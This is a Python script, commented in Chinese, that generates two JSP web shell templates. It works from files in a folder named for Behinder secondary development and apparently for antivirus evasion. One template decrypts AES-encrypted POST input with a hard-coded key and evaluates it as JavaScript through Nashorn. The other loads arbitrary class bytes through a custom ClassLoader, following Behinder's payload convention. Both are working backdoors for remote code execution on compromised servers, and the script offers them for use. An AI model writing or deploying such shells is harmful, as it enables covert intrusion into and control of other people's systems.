# -*- coding: utf-8 -*-
"""从 jsp_c6e_cmd.jsp 派生两个"任意代码执行"模板：
   A: jsp_c6e_code_js.jsp  —— Nashorn ScriptEngine eval（JDK 8~14）
   B: jsp_c6e_code_cls.jsp —— ClassLoader.defineClass 加载 class 字节（全版本，冰蝎 payload 规范）
   只替换 <% %> 主逻辑，<%! %> 里的纯 Java AES 部分原样保留。"""
import os, re

SRC = r"D:/冰蝎二开/work/univ-build/freekill/jsp_c6e_cmd.jsp"
DST_DIR = r"D:/冰蝎二开/work/univ-build/freekill"

t = open(SRC, encoding="utf-8").read()
# 结构: <%@ page ...%><%! ...AES... %><% 主逻辑 %>
i = t.rfind("%><%")  # 第二个分隔点（AES 结束后）
assert i > 0, "split marker not found"
head = t[:i + 2]          # 只到 %>（body 自带开头 <%）
assert head.endswith("%>")

A = '''<%
if("POST".equals(request.getMethod())){
	String ln=request.getReader().readLine();
	if(ln!=null){
		byte[] pt=Pd7(java.util.Base64.getDecoder().decode(ln.trim()),"e45e329feb5d925b".getBytes("US-ASCII"));
		String code=new String(pt,"UTF-8").trim();
		java.io.ByteArrayOutputStream bo=new java.io.ByteArrayOutputStream();
		java.io.PrintStream old=System.out;
		try{
			System.setOut(new java.io.PrintStream(bo,true,"UTF-8"));
			Object rt=null;
			try{
				javax.script.ScriptEngine se=new javax.script.ScriptEngineManager().getEngineByName("js");
				if(se!=null){rt=se.eval(code);}else{bo.write("NO_JS_ENGINE".getBytes("UTF-8"));}
			}finally{
				System.out.flush();
				System.setOut(old);
			}
			String rs=new String(bo.toByteArray(),"UTF-8");
			if(rs.length()==0&&rt!=null){rs=String.valueOf(rt);}
			response.setContentType("text/plain");
			response.getOutputStream().write(java.util.Base64.getEncoder().encode(Pe7(rs.getBytes("UTF-8"),"e45e329feb5d925b".getBytes("US-ASCII"))));
			response.getOutputStream().flush();
		}catch(Throwable tw){System.setOut(old);}
	}
}
%>
'''

B = '''<%
if("POST".equals(request.getMethod())){
	String ln=request.getReader().readLine();
	if(ln!=null){
		byte[] pt=Pd7(java.util.Base64.getDecoder().decode(ln.trim()),"e45e329feb5d925b".getBytes("US-ASCII"));
		try{
			class Ld extends ClassLoader{
				Ld(ClassLoader p){super(p);}
				Class d(byte[] b){return super.defineClass(null,b,0,b.length);}
			}
			Ld ld=new Ld(ClassLoader.getSystemClassLoader());
			Object o=ld.d(pt).newInstance();
			o.equals(pageContext);
		}catch(Throwable tw){}
	}
}
%>
'''

for name, body in [("jsp_c6e_code_js.jsp", A), ("jsp_c6e_code_cls.jsp", B)]:
    out = head + body
    open(os.path.join(DST_DIR, name), "w", encoding="utf-8", newline="\n").write(out)
    print("WROTE", name, len(out.encode("utf-8")), "bytes")
